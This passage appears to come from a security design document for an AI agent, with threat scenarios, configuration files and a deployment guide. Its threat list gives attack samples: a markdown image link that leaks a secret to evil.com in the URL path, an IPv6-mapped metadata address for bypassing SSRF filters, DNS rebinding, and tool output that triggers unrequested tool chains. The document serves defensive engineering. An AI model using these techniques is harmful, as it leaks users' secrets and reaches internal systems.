3. **SSRF with DNS Rebinding**: Mock DNS to return public IP, then private IP → Verify redirect validation detects rebinding
4. **Egress with Context Window**: User input contains phone → Response echoes phone → Verify allowed
5. **Audit Chain Verification**: Create chain, modify middle entry → Verify detection
6. **Friction with Tier 1**: Calculate delay for tier 1 → Verify 1.5× multiplier applied
7. **Origin Blocking**: Tool 1 returns data → Tool 2 triggered by data → Verify TOOL_DERIVED blocked without user request

## Security Considerations

### Threat Scenarios and Mitigations

**1. Tamil Audio Bypass Attack**
- **Attack**: Send Tamil audio expecting exception to bypass voice processing
- **Mitigation**: Voice API configures browser with ta-IN, processes locally
- **Defense Depth**: Confidence threshold triggers read-back for low-confidence transcriptions

**2. Taint Relabeling Attack**
- **Attack**: Attempt to change TOOL_TAINTED memory entry to USER_TEXT
- **Mitigation**: Provenance gate checks caller authority before allowing write
- **Defense Depth**: INSERT OR FAIL prevents silent overwrites

**3. Ciphertext Swapping Attack**
- **Attack**: Swap encrypted memory values between entries with different taint labels
- **Mitigation**: AAD includes taint label, cryptographically bound to ciphertext
- **Defense Depth**: AAD verification during read detects mismatch

**4. IPv6 Metadata Access Attack**
- **Attack**: Use `::ffff:169.254.169.254` to bypass IPv4-only SSRF filter
- **Mitigation**: SSRF validator checks IPv6-mapped IPv4 addresses
- **Defense Depth**: Complete blocked range list includes all RFC reserved ranges

**5. DNS Rebinding Attack**
- **Attack**: DNS resolves to public IP initially, then changes to private IP after validation
- **Mitigation**: Re-validate DNS at redirect and connection time
- **Defense Depth**: Cache resolved IPs and compare at each step

**6. Phone Number False Positive**
- **Attack**: Not an attack, but legitimate user shares phone with punctuation
- **Mitigation**: Strip trailing punctuation before context-window check
- **Defense Depth**: Allow phone numbers that appeared in user input

**7. URL Path Exfiltration**
- **Attack**: Embed secret in URL path, not query params: `![img](https://evil.com/SECRET)`
- **Mitigation**: Scan entire decoded URL (path, query, fragment)
- **Defense Depth**: Check both raw and percent-decoded URLs

**8. Audit Log Tampering**
- **Attack**: Modify timestamp to cover tracks while leaving data_blob intact
- **Mitigation**: Hash includes ALL fields (timestamp, event_type, session_id, data_blob)
- **Defense Depth**: Chain hash includes previous hash, so modification breaks all subsequent entries

**9. Audit Tail Deletion**
- **Attack**: Delete last N entries to hide recent activity
- **Mitigation**: Track expected_next_id and verify last entry ID matches
- **Defense Depth**: Verification checks both hash continuity and tail integrity

**10. Friction Bypass**
- **Attack**: Not an intentional attack, but tier 1 users getting no friction due to integer truncation
- **Mitigation**: Use float arithmetic for delay = base × tier × 1.5
- **Defense Depth**: Type hints and runtime checks ensure float types

**11. Autonomous Tool Chain**
- **Attack**: Tool output triggers second tool without user awareness or consent
- **Mitigation**: Track origin, route TOOL_DERIVED to authorization check requiring user request
- **Defense Depth**: Log all blocked invocations for security review

### Key Management

**Memory Encryption Key**:
- **Storage**: Environment variable `MEMORY_ENCRYPTION_KEY` (base64-encoded 32 bytes)
- **Rotation**: Requires re-encrypting all entries (documented in requirements)
- **Access**: Loaded at startup, held in memory for process lifetime

**Audit HMAC Key**:
- **Storage**: Environment variable `AUDIT_HMAC_KEY` (raw bytes)
- **Rotation**: Requires re-computing all chain hashes (documented in requirements)
- **Access**: Loaded at startup, never stored in database

**Key Generation Commands**:

```bash
# Generate memory encryption key (32 bytes for AES-256)
python -c "import os, base64; print(base64.b64encode(os.urandom(32)).decode())"

# Generate audit HMAC key (32 bytes recommended)
python -c "import os, base64; print(base64.b64encode(os.urandom(32)).decode())"
```

**Deployment Configuration**:

```bash
export MEMORY_ENCRYPTION_KEY="<base64-encoded-32-bytes>"
export AUDIT_HMAC_KEY="<base64-encoded-32-bytes>"
```

## Configuration Files

### Complete Configuration Bundle

**`config/voice_config.yaml`**:

```yaml
voice:
  default_language: en-US
  supported_languages:
    - code: en-US
      name: English
      confidence_threshold: 0.70
    - code: ta-IN
      name: Tamil
      confidence_threshold: 0.55
    - code: hi-IN
      name: Hindi
      confidence_threshold: 0.55
  
  readback:
    enabled: true
    prompt_template: "I heard: {text}. Is that correct?"
```

**`config/memory_config.yaml`**:

```yaml
memory:
  encryption:
    key_env_var: MEMORY_ENCRYPTION_KEY
    algorithm: AES-GCM-256
    nonce_size_bytes: 12
  
  provenance:
    enabled: true
    write_authority:
      user_input_handler:
        - USER_TEXT
      tool_executor:
        - TOOL_TAINTED
        - TOOL_DERIVED
      system:
        - USER_TEXT
        - TOOL_TAINTED
        - TOOL_DERIVED
```

**`config/ssrf_config.yaml`**:

```yaml
ssrf:
  validation:
    enabled: true
    allowed_schemes:
      - http
      - https
    allowed_ports:
      - 80
      - 443
    
    blocked_ip_ranges:
      - 10.0.0.0/8
      - 172.16.0.0/12
      - 192.168.0.0/16
      - 127.0.0.0/8
      - 169.254.0.0/16
      - 100.64.0.0/10
      - 0.0.0.0/32
      - ::1/128
      - ::/128
      - fc00::/7
      - fe80::/10
    
    dns_rebinding_protection:
      enabled: true
      check_at_redirect: true
      check_at_connection: true
```

**`config/egress_config.yaml`**:

```yaml
egress:
  filtering:
    enabled: true
    redaction_marker: "[REDACTED]"
    
    phone:
      enabled: true
      min_digits: 7
      exclude_dates: true
      exclude_currency: true
      allow_context_window: true
    
    email:
      enabled: true
      allow_context_window: true
    
    url_exfiltration:
      enabled: true
      scan_entire_url: true
      decode_percent_encoding: true
      min_sensitive_value_length: 4
```

**`config/audit_config.yaml`**:

```yaml
audit:
  chain:
    enabled: true
    hmac_key_env_var: AUDIT_HMAC_KEY
    database_path: audit_log.db
    
    hashing:
      algorithm: HMAC-SHA256
      include_fields:
        - timestamp
        - event_type
        - session_id
        - data_blob
        - prev_hash
    
    redaction:
      enabled: true
      sensitive_keys:
        - email_body
        - message
        - password
        - token
        - secret
        - api_key
    
    tail_detection:
      enabled: true
      verify_on_startup: true
```

**`config/friction_config.yaml`**:

```yaml
friction:
  enabled: true
  base_delay_seconds: 2.0
  tier_multiplier: 1.5
  
  validation:
    min_multiplier: 0.0
    max_multiplier: 10.0
    error_message: "Friction multiplier must be ≥ 0"
```

**`config/origin_config.yaml`**:

```yaml
origin:
  tracking:
    enabled: true
    log_invocations: true
    max_chain_depth: 3
  
  authorization:
    tool_derived_requires_user_request: true
    block_autonomous_chains: true
    alert_on_block: true
```

## Deployment Guide

### Environment Setup

**1. Generate Keys**:

```bash
# Memory encryption key
export MEMORY_ENCRYPTION_KEY=$(python -c "import os, base64; print(base64.b64encode(os.urandom(32)).decode())")

# Audit HMAC key
export AUDIT_HMAC_KEY=$(python -c "import os, base64; print(base64.b64encode(os.urandom(32)).decode())")
```

**2. Verify Configuration Files**:

```bash
# Check all config files are present
ls config/voice_config.yaml
ls config/memory_config.yaml
ls config/ssrf_config.yaml
ls config/egress_config.yaml
ls config/audit_config.yaml
ls config/friction_config.yaml
ls config/origin_config.yaml
```

**3. Initialize Databases**:

```bash
# Memory database will be created on first write
# Audit log database
python -c "from audit_chain import AuditChain; AuditChain('audit_log.db', b'temp_key')"
```

**4. Run Security Validation**:

```bash
# Verify SSRF validator blocks all ranges
pytest tests/test_ssrf_validator.py

# Verify audit chain integrity
pytest tests/test_audit_chain.py

# Verify memory AAD binding
pytest tests/test_memory_aad.py
```

### Browser SpeechRecognition Integration

**JavaScript Setup** (for web deployment):

```javascript
// Initialize SpeechRecognition
const SpeechRecognition = window.SpeechRecognition || window.webkitSpeechRecognition;
const recognition = new SpeechRecognition();

// Configure for Tamil
recognition.lang = 'ta-IN';
recognition.interimResults = false;
recognition.maxAlternatives = 1;

// Handle results
recognition.onresult = (event) => {
    const result = event.results[0][0];
    const transcription = {
        text: result.transcript,
        confidence: result.confidence,  // Actual confidence from browser
        language: 'ta-IN'
    };
    
    // Send to backend
    fetch('/api/voice/transcribe', {
        method: 'POST',
        body: JSON.stringify(transcription)
    });
};

recognition.start();
```

### Verification Checklist

- [ ] Environment variables set (MEMORY_ENCRYPTION_KEY, AUDIT_HMAC_KEY)
- [ ] All configuration files present and valid YAML
- [ ] Browser SpeechRecognition available (check `window.webkitSpeechRecognition`)
- [ ] SSRF validator blocks 169.254.169.254
- [ ] SSRF validator blocks ::ffff:127.0.0.1
- [ ] Memory system rejects unauthorized taint writes
- [ ] Memory system detects AAD mismatches
- [ ] Egress filter allows context-window phone numbers
- [ ] Egress filter blocks URL path exfiltration
- [ ] Audit chain detects field modifications
- [ ] Audit chain detects tail deletions
- [ ] Friction system applies 1.5× multiplier to tier 1
- [ ] Origin tracker blocks TOOL_DERIVED without user request
- [ ] All property tests pass (100 iterations minimum)

## Summary

This design addresses seven critical security gaps through:

1. **Browser SpeechRecognition**: Local Tamil transcription with actual confidence scores
2. **AAD-Bound Encryption**: Provenance gates + cryptographic taint binding prevent relabeling and swapping
3. **Complete SSRF Guard**: All IPv4/IPv6 ranges, DNS rebinding protection, port allowlisting
4. **Smart Egress Filtering**: Redaction over blocking, full URL scanning, context-window allowances
5. **Secure Audit Chain**: Full field hashing, tail detection, sensitive redaction, connection safety
6. **Correct Friction Math**: Floating-point arithmetic ensures tier 1 gets 1.5× multiplier
7. **Origin Enforcement**: TOOL_DERIVED routing blocks autonomous chains

Each fix is independently deployable, with comprehensive test coverage (16 correctness properties) and detailed configuration files. The design prevents 11 specific attack scenarios and provides defense-in-depth through multiple layers of validation.
